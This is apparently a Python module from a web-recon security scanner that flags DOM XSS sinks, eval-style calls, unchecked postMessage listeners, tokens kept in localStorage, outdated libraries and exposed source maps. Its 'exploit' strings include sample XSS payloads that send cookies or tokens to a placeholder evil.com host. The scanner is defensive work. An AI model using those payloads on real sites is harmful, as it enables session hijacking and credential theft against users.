"""
JavaScript security scanner for WebRipper Recon.

Scans downloaded JS/TS files for DOM XSS sinks, dangerous functions,
sensitive storage, outdated libraries, and source map exposure.
"""

from __future__ import annotations

import hashlib
import os
import re
import time
from typing import Dict, List, Optional, Tuple

from .base import BaseScanner
from ..models import Finding, ScanResult, Severity

_JS_EXTENSIONS = (".js", ".mjs", ".cjs", ".jsx", ".ts", ".tsx", ".vue", ".svelte")
_LIB_KEYWORDS = ("jquery", "angular", "lodash", "moment", "bootstrap")

# ---------------------------------------------------------------------------
# DOM XSS sinks
# ---------------------------------------------------------------------------

_XSS_SINKS: List[Tuple[str, re.Pattern, Severity, str, str, str]] = [
    # (title, pattern, severity, description, exploit, cwe)
    (
        "innerHTML assignment",
        re.compile(r"""\.innerHTML\s*(?:\+=|=(?!=))(?!\s*["'`][^"'`]*["'`]\s*(?:[;,\n\r)]|$))"""),
        Severity.HIGH,
        "Direct innerHTML assignment with dynamic data enables DOM-based XSS.",
        "Attacker crafts URL with payload: ?param=<img src=x onerror=fetch('https://evil.com/steal?c='+document.cookie)> — if the parameter reaches innerHTML, arbitrary JS executes in the victim's browser, stealing cookies, keylogging, or injecting phishing forms.",
        "CWE-79",
    ),
    (
        "outerHTML assignment",
        re.compile(r"""\.outerHTML\s*(?:\+=|=(?!=))"""),
        Severity.HIGH,
        "outerHTML assignment with user input enables DOM-based XSS.",
        "Same as innerHTML — attacker injects HTML that replaces DOM elements. Can inject script tags or event handlers to execute arbitrary code.",
        "CWE-79",
    ),
    (
        "document.write() call",
        re.compile(r"""document\.write\s*\("""),
        Severity.HIGH,
        "document.write() with dynamic data enables DOM-based XSS.",
        "Attacker injects script via URL parameter that reaches document.write(). Browser parses injected HTML/JS, executing attacker's code with full page access.",
        "CWE-79",
    ),
    (
        "eval() call",
        re.compile(r"""\beval\s*\("""),
        Severity.HIGH,
        "eval() executes arbitrary code strings — a critical injection sink.",
        "If user-controllable data reaches eval(), attacker achieves arbitrary JS execution: eval(userInput) where userInput = 'fetch(\"https://evil.com/steal\",{method:\"POST\",body:document.cookie})' — full browser compromise.",
        "CWE-95",
    ),
    (
        "Function() constructor",
        re.compile(r"""\bFunction\s*\("""),
        Severity.HIGH,
        "Function() constructor creates functions from strings — equivalent to eval().",
        "new Function(userInput)() executes arbitrary code. Attacker provides code string that steals data, modifies DOM, or redirects user.",
        "CWE-95",
    ),
    (
        "setTimeout with string argument",
        re.compile(
            r"""\bsetTimeout\s*\(\s*(?:['"`]|(?:[a-zA-Z0-9_$.]+\s*\+)|(?:\w+\.)*(?:location|document|window|history|navigator)\b|(?:decodeURI|decodeURIComponent|unescape|atob)\s*\(|(?:string|code|payload|data|input|cmd|buf|msg|eval|val|param|user|query|hash|search|str|text)\b)""",
            re.IGNORECASE,
        ),
        Severity.MEDIUM,
        "setTimeout() with string argument acts like eval().",
        "setTimeout('alert(1)', 0) executes the string as code. If user input reaches the string argument, attacker gets code execution.",
        "CWE-95",
    ),
    (
        "setInterval with string argument",
        re.compile(
            r"""\bsetInterval\s*\(\s*(?:['"`]|(?:[a-zA-Z0-9_$.]+\s*\+)|(?:\w+\.)*(?:location|document|window|history|navigator)\b|(?:decodeURI|decodeURIComponent|unescape|atob)\s*\(|(?:string|code|payload|data|input|cmd|buf|msg|eval|val|param|user|query|hash|search|str|text)\b)""",
            re.IGNORECASE,
        ),
        Severity.MEDIUM,
        "setInterval() with string argument acts like eval().",
        "Same as setTimeout — string arguments are executed as code repeatedly.",
        "CWE-95",
    ),
    (
        "jQuery .html() assignment",
        re.compile(r"""\.html\s*\(\s*(?!["'`][a-zA-Z0-9_\s-]*["'`]\s*\))[^)]+"""),
        Severity.HIGH,
        "jQuery .html() with dynamic content enables DOM-based XSS.",
        "Attacker injects HTML via parameter into jQuery's .html() method, executing arbitrary script in the victim's context.",
        "CWE-79",
    ),
]

# ---------------------------------------------------------------------------
# Dangerous patterns
# ---------------------------------------------------------------------------

_DANGEROUS_PATTERNS: List[Tuple[str, re.Pattern, Severity, str, str, str]] = [
    (
        "postMessage without origin check",
        re.compile(r"""addEventListener\s*\(\s*['"]message['"]"""),
        Severity.MEDIUM,
        "Message event listener may accept messages from any origin without validation.",
        "Attacker opens target in iframe and sends crafted postMessage from evil.com. If the handler doesn't check event.origin, attacker controls the message data — potentially triggering XSS, navigation, or data exfiltration.",
        "CWE-346",
    ),
    (
        "location.href assignment from input",
        re.compile(r"""(?:(?:window\.)?location(?:\.href)?\s*=(?!=)(?!\s*(?:["'`][^"'`]*["'`]\s*(?:[;,\n\r)]|$)|(?:null|undefined|true|false|\d+(?:\.\d+)?)\s*(?:[;,\n\r)]|$)))|(?:location\.replace|location\.assign|window\.open)\s*\((?!\s*["'`][^"'`]*["'`]\s*[,)]))"""),
        Severity.MEDIUM,
        "Dynamic URL redirect — potential open redirect or javascript: URI injection.",
        "Attacker crafts: ?redirect=javascript:fetch('https://evil.com/steal?c='+document.cookie). If the parameter reaches location.href, the JS executes. Even without javascript:, open redirects enable phishing: victim sees trusted domain, gets sent to evil.com login page.",
        "CWE-601",
    ),
    (
        "localStorage storing sensitive data",
        re.compile(r"""localStorage\.setItem\s*\(\s*['"](?:token|auth|session|jwt|password|secret|api_key|access_token|refresh_token|credential)""", re.IGNORECASE),
        Severity.HIGH,
        "Sensitive data stored in localStorage — accessible to any XSS and never expires.",
        "localStorage is accessible via document.cookie-equivalent: any XSS on the domain reads ALL localStorage data. Unlike cookies with HttpOnly, there's NO protection. Attacker's XSS payload: fetch('https://evil.com/steal?token='+localStorage.getItem('token'))",
        "CWE-922",
    ),
    (
        "sessionStorage storing sensitive data",
        re.compile(r"""sessionStorage\.setItem\s*\(\s*['"](?:token|auth|session|jwt|password|secret|api_key|access_token)""", re.IGNORECASE),
        Severity.MEDIUM,
        "Sensitive data in sessionStorage — accessible to XSS within the tab's lifetime.",
        "Same risk as localStorage but limited to the tab session. Any XSS reads it: sessionStorage.getItem('token'). Less severe because it doesn't persist across tabs.",
        "CWE-922",
    ),
]

# ---------------------------------------------------------------------------
# Outdated library detection
# ---------------------------------------------------------------------------

_LIB_PATTERNS: List[Tuple[str, re.Pattern, str, str, str]] = [
    (
        "jQuery",
        re.compile(r"""(?:jquery(?:[.\-_/@ ]+v?|\s+javascript\s+library\s+v?)|jquery(?:\.min)?\.js\?(?:ver|v)=)(\d+\.\d+(?:\.\d+)?)""", re.IGNORECASE),
        "3.5.0",
        "jQuery < 3.5.0 has XSS vulnerabilities (CVE-2020-11022, CVE-2020-11023) in .html() and .append() methods.",
        "CWE-79",
    ),
    (
        "Angular.js",
        re.compile(r"""(?:angular(?:js)?[.\-_/@ ]+v?|angular(?:\.min)?\.js\?(?:ver|v)=)(\d+\.\d+\.\d+)""", re.IGNORECASE),
        "1.6.0",
        "AngularJS < 1.6 has sandbox escape vulnerabilities allowing template injection → XSS.",
        "CWE-79",
    ),
    (
        "Lodash",
        re.compile(r"""(?:lodash[.\-_/@ ]+v?|lodash(?:\.min)?\.js\?(?:ver|v)=)(\d+\.\d+\.\d+)""", re.IGNORECASE),
        "4.17.21",
        "Lodash < 4.17.21 has prototype pollution (CVE-2021-23337) enabling RCE in some contexts.",
        "CWE-1321",
    ),
    (
        "Moment.js",
        re.compile(r"""(?:moment[.\-_/@ ]+v?|moment(?:\.min)?\.js\?(?:ver|v)=)(\d+\.\d+\.\d+)""", re.IGNORECASE),
        "2.29.4",
        "Moment.js < 2.29.4 has ReDoS vulnerability (CVE-2022-31129) and is deprecated.",
        "CWE-1333",
    ),
    (
        "Bootstrap",
        re.compile(r"""(?:bootstrap(?!-icons)[.\-_/@ ]+v?|bootstrap(?:\.min)?\.(?:js|css)\?(?:ver|v)=)(\d+\.\d+\.\d+)""", re.IGNORECASE),
        "5.2.0",
        "Bootstrap < 5.2 has XSS vulnerabilities in tooltip and popover components.",
        "CWE-79",
    ),
]


def _version_lt(v1: str, v2: str) -> bool:
    """Check if version v1 < v2 with numeric zero-padding."""
    try:
        p1 = [int(x) for x in v1.split(".")]
        p2 = [int(x) for x in v2.split(".")]
        max_len = max(len(p1), len(p2))
        p1.extend([0] * (max_len - len(p1)))
        p2.extend([0] * (max_len - len(p2)))
        return p1 < p2
    except (ValueError, AttributeError):
        return False


# ---------------------------------------------------------------------------
# Scanner
# ---------------------------------------------------------------------------

class JavaScriptScanner(BaseScanner):
    """Scans JS files for DOM XSS sinks, dangerous patterns, and outdated libraries."""

    @property
    def name(self) -> str:
        return "javascript"

    @property
    def description(self) -> str:
        return "Scans for DOM XSS sinks, dangerous functions, sensitive storage, and outdated libraries"

    def scan(self) -> ScanResult:
        start = time.time()
        all_files = (
            getattr(self._report, "files", None)
            or getattr(self._report, "downloaded_files", None)
            or []
        ) if self._report else []

        js_files = []
        html_files = []
        seen_js_paths = set()
        for f in all_files:
            if getattr(f, "error", "") or not getattr(f, "local_path", ""):
                continue
            lower = f.local_path.lower()
            ct = (getattr(f, "content_type", "") or "").lower()
            if any(lower.endswith(ext) for ext in _JS_EXTENSIONS) or "javascript" in ct or "ecmascript" in ct:
                js_files.append(f)
                seen_js_paths.add(f.local_path)
            elif any(lower.endswith(ext) for ext in (".html", ".htm", ".php", ".asp", ".aspx", ".jsp")) or "text/html" in ct:
                html_files.append(f)

        self._sink_counts: Dict[tuple, int] = {}
        self._sink_first: Dict[tuple, Finding] = {}
        self._sink_first_by_evidence: Dict[tuple, Finding] = {}
        self._sink_urls: Dict[int, set] = {}
        self._log(f"Scanning {len(js_files)} JavaScript files...")
        seen_libs: set = set()

        for f in js_files:
            self._scan_file(f.local_path, f.url, seen_libs)

        self._scan_html_inline_scripts(html_files, seen_libs)

        # Check for source maps
        self._check_source_maps()

        self._log(f"JS scan complete: {len(self._findings)} findings")
        return self._build_result(start, files_scanned=len(js_files) + len(html_files))

    def _scan_html_inline_scripts(self, html_files: list, seen_libs: Optional[set] = None) -> None:
        """Extract and scan inline <script> blocks, on* handlers, and library refs from HTML files."""
        if seen_libs is None:
            seen_libs = set()
        for hf in html_files:
            try:
                if not os.path.isfile(hf.local_path):
                    continue
                size = os.path.getsize(hf.local_path)
                if size > 2_000_000:
                    continue
                with open(hf.local_path, "r", encoding="utf-8", errors="ignore") as f:
                    content = f.read()

                from bs4 import BeautifulSoup
                soup = BeautifulSoup(content, "html.parser")

                # Scan <script src=...> and <link href=...> for outdated libraries
                for tag in soup.find_all(["script", "link"]):
                    ref = tag.get("src") or tag.get("href")
                    if isinstance(ref, str) and ref.strip():
                        self._check_libraries(ref.strip(), hf.local_path, hf.url, ln=0, seen_libs=seen_libs)

                # Scan inline <script> tags
                script_idx = 0
                for script in soup.find_all("script"):
                    if script.get("src"):
                        continue
                    script_type = (script.get("type") or "").lower()
                    if any(t in script_type for t in ("json", "ld+json", "importmap")):
                        continue
                    script_body = script.get_text()
                    if not script_body.strip():
                        continue
                    script_idx += 1
                    virtual_url = f"{hf.url}#inline-script-{script_idx}"
                    virtual_fp = f"{hf.local_path}#inline-script-{script_idx}"
                    for line_num, line in enumerate(script_body.splitlines(), 1):
                        self._check_xss_sinks(line, virtual_fp, virtual_url, line_num)
                        self._check_dangerous(line, virtual_fp, virtual_url, line_num)
                        if line_num <= 20 or len(line) > 500 or any(kw in line.lower() for kw in _LIB_KEYWORDS):
                            self._check_libraries(line, virtual_fp, virtual_url, ln=line_num, seen_libs=seen_libs)

                # Scan inline on* event handler attributes
                for tag in soup.find_all(True):
                    for attr, val in tag.attrs.items():
                        if attr.lower().startswith("on") and isinstance(val, str) and val.strip():
                            virtual_url = f"{hf.url}#{tag.name}[{attr}]"
                            virtual_fp = f"{hf.local_path}#{tag.name}[{attr}]"
                            self._check_xss_sinks(val, virtual_fp, virtual_url, 1)
                            self._check_dangerous(val, virtual_fp, virtual_url, 1)
            except Exception as e:
                self._log(f"Error scanning inline scripts in {hf.url}: {e}")

    def _scan_file(self, filepath: str, url: str, seen_libs: Optional[set] = None) -> None:
        if seen_libs is None:
            seen_libs = set()
        try:
            if not os.path.isfile(filepath):
                return
            size = os.path.getsize(filepath)
            if size > 2_000_000:
                return

            if url:
                self._check_libraries(url, filepath, url, ln=0, seen_libs=seen_libs)

            with open(filepath, "r", encoding="utf-8", errors="ignore") as f:
                for line_num, line in enumerate(f, 1):
                    self._check_xss_sinks(line, filepath, url, line_num)
                    self._check_dangerous(line, filepath, url, line_num)
                    if line_num <= 20 or len(line) > 500 or any(kw in line.lower() for kw in _LIB_KEYWORDS):
                        self._check_libraries(line, filepath, url, ln=line_num, seen_libs=seen_libs)
        except (OSError, IOError):
            pass

    @staticmethod
    def _extract_snippet(line: str, start: int, end: int) -> str:
        """Return a local snippet around a match, especially for minified single-line bundles."""
        if len(line) <= 200:
            return line.strip()[:200]
        ctx_start = max(0, start - 60)
        ctx_end = min(len(line), end + 100)
        return line[ctx_start:ctx_end].strip()[:200]


    # One finding per (title, file): minified vendored bundles
    # otherwise emit repeated identical HIGH findings (same sink
    # class, same bundle, different minified offsets) that bury real
    # results and inflate counts. Occurrence total and the first
    # location are kept on the representative finding.
    #
    # Identical title+evidence also collapses across URLs/files: the
    # same inline script (or shared bundle) is served on every crawled
    # page, so one innerHTML sink repeated on 30 pages is one finding
    # with an occurrence count and affected-URL sample, not 30.
    _MAX_SINK_FINDINGS_PER_FILE = 1

    def _add_capped_sink_finding(self, finding: Finding) -> None:
        counts = getattr(self, "_sink_counts", None)
        if counts is None:
            counts = self._sink_counts = {}
            self._sink_first = {}
            self._sink_first_by_evidence = {}
            self._sink_urls = {}
        evidence_norm = re.sub(r"\s+", " ", finding.evidence or "").strip()
        evidence_key = (
            finding.title,
            hashlib.sha256(
                evidence_norm.encode("utf-8", "ignore")).hexdigest(),
        )
        file_key = (finding.title, finding.url, finding.file_path)
        page_url = (finding.url or "").split("#", 1)[0]
        rep = self._sink_first_by_evidence.get(evidence_key) \
            or self._sink_first.get(file_key)
        if rep is None:
            self._sink_first[file_key] = finding
            self._sink_first_by_evidence[evidence_key] = finding
            self._sink_urls[id(finding)] = {page_url} if page_url else set()
            finding.metadata["occurrences"] = 1
            finding.metadata["evidence_hash"] = evidence_key[1][:16]
            self._add_finding(finding)
            return
        # Register this file/evidence against the representative so
        # later repeats in the same file collapse onto it too.
        self._sink_first.setdefault(file_key, rep)
        self._sink_first_by_evidence.setdefault(evidence_key, rep)
        rep.metadata["occurrences"] = \
            int(rep.metadata.get("occurrences", 1)) + 1
        urls = self._sink_urls.setdefault(id(rep), set())
        if page_url:
            urls.add(page_url)
        if len(urls) > 1:
            rep.metadata["affected_count"] = len(urls)
            rep.metadata["affected_urls"] = sorted(urls)[:10]

    # Vendored third-party code (source-map-reconstructed
    # node_modules, known vendor bundles) is not first-party sink
    # surface: React/core-js/swagger internals otherwise emit
    # dozens of HIGH POSSIBLE findings (Function("return this"),
    # framework innerHTML) that bury real sinks. Library-version
    # and source-map checks still run on vendored files.
    _VENDOR_BASENAMES = (
        "swagger-ui-bundle.js",
        "swagger-ui-standalone-preset.js",
    )

    @classmethod
    def _is_vendored(cls, fp: str, url: str) -> bool:
        for value in (fp or "", url or ""):
            norm = value.replace("\\", "/").lower()
            if "/node_modules/" in norm or norm.startswith("node_modules/"):
                return True
            base = norm.rsplit("/", 1)[-1].split("#", 1)[0].split("?", 1)[0]
            if base in cls._VENDOR_BASENAMES:
                return True
        return False

    @staticmethod
    def _is_comment_only(line: str) -> bool:
        stripped = line.strip()
        return stripped.startswith(("//", "*", "/*"))

    # Constant global-this idiom, not code injection.
    _SAFE_FUNCTION_IDIOM = re.compile(
        r"""\bFunction\s*\(\s*(['"])return this\1\s*\)"""
    )

    def _check_xss_sinks(self, line: str, fp: str, url: str, ln: int) -> None:
        if self._is_vendored(fp, url) or self._is_comment_only(line):
            return
        for title, pattern, severity, desc, exploit, cwe in _XSS_SINKS:
            for m in pattern.finditer(line):
                if title == "Function() constructor" and self._SAFE_FUNCTION_IDIOM.match(line, m.start()):
                    continue
                self._add_capped_sink_finding(Finding(
                    severity=severity,
                    category="javascript",
                    title=title,
                    description=desc,
                    evidence=self._extract_snippet(line, m.start(), m.end()),
                    file_path=fp,
                    line_number=ln,
                    url=url,
                    remediation="Use textContent instead of innerHTML. Sanitize all user input before DOM insertion. Use DOMPurify for HTML sanitization.",
                    metadata={
                        "exploit": exploit,
                        "impact": "Arbitrary JavaScript execution in victim's browser — session hijacking, data theft, account takeover",
                        "cwe": cwe,
                        "owasp": "A03:2021 Injection",
                        "time_to_exploit": "~10 minutes if user input reaches this sink",
                    },
                ))

    def _check_dangerous(self, line: str, fp: str, url: str, ln: int) -> None:
        if self._is_vendored(fp, url) or self._is_comment_only(line):
            return
        for title, pattern, severity, desc, exploit, cwe in _DANGEROUS_PATTERNS:
            for m in pattern.finditer(line):
                self._add_capped_sink_finding(Finding(
                    severity=severity,
                    category="javascript",
                    title=title,
                    description=desc,
                    evidence=self._extract_snippet(line, m.start(), m.end()),
                    file_path=fp,
                    line_number=ln,
                    url=url,
                    remediation="Validate and sanitize all external input. Check event.origin for postMessage. Use allowlists for redirects.",
                    metadata={
                        "exploit": exploit,
                        "impact": "Varies: XSS, open redirect, data theft, or session hijacking",
                        "cwe": cwe,
                        "owasp": "A03:2021 Injection",
                        "time_to_exploit": "~15 minutes",
                    },
                ))

    def _check_libraries(
        self, line: str, filepath: str, url: str, ln: int = 0, seen_libs: Optional[set] = None,
    ) -> None:
        for lib_name, pattern, safe_ver, desc, cwe in _LIB_PATTERNS:
            m = pattern.search(line)
            if m:
                version = m.group(1)
                # Same library+version on every page is one finding.
                dedup_key = (lib_name, version)
                if seen_libs is not None:
                    if dedup_key in seen_libs:
                        continue
                    seen_libs.add(dedup_key)
                if _version_lt(version, safe_ver):
                    self._add_finding(Finding(
                        severity=Severity.MEDIUM,
                        category="javascript",
                        title=f"Outdated {lib_name} ({version} < {safe_ver})",
                        description=desc,
                        evidence=f"{lib_name} version {version} detected (safe: >= {safe_ver})",
                        file_path=filepath,
                        line_number=ln,
                        url=url,
                        remediation=f"Update {lib_name} to version {safe_ver} or later. Check the changelog for breaking changes.",
                        metadata={
                            "exploit": f"Known CVEs exist for {lib_name} < {safe_ver}. Attackers use automated scanners to detect outdated libraries and apply known exploits. Public exploit code is typically available on GitHub.",
                            "impact": "Depends on the specific CVE — typically XSS, prototype pollution, or ReDoS",
                            "cwe": cwe,
                            "owasp": "A06:2021 Vulnerable and Outdated Components",
                            "time_to_exploit": "~5 minutes with known exploit",
                        },
                    ))

    def _check_source_maps(self) -> None:
        map_files = self._get_downloaded_files(extensions=(".map",))
        for f in map_files:
            if not f.local_path or not os.path.isfile(f.local_path):
                continue
            try:
                map_size = os.path.getsize(f.local_path)
            except OSError:
                continue
            self._add_finding(Finding(
                severity=Severity.MEDIUM,
                category="javascript",
                title="Source map file exposed",
                description="Source map exposes the original, unminified source code including comments, variable names, and file structure.",
                evidence=f"Source map: {os.path.basename(f.local_path)} ({map_size} bytes)",
                file_path=f.local_path,
                url=f.url,
                remediation="Remove .map files from production servers. Configure build tools to not generate source maps for production, or restrict access via server configuration.",
                metadata={
                    "exploit": "Attacker downloads the .map file and reconstructs the full original source code using 'source-map-explorer' or browser DevTools. This reveals: internal API endpoints, business logic, authentication flows, commented-out debug code, internal documentation, and potentially hardcoded secrets that were 'hidden' by minification.",
                    "impact": "Full source code disclosure — reveals attack surface, internal architecture, and potentially secrets",
                    "cwe": "CWE-540",
                    "owasp": "A05:2021 Security Misconfiguration",
                    "time_to_exploit": "~2 minutes",
                },
            ))
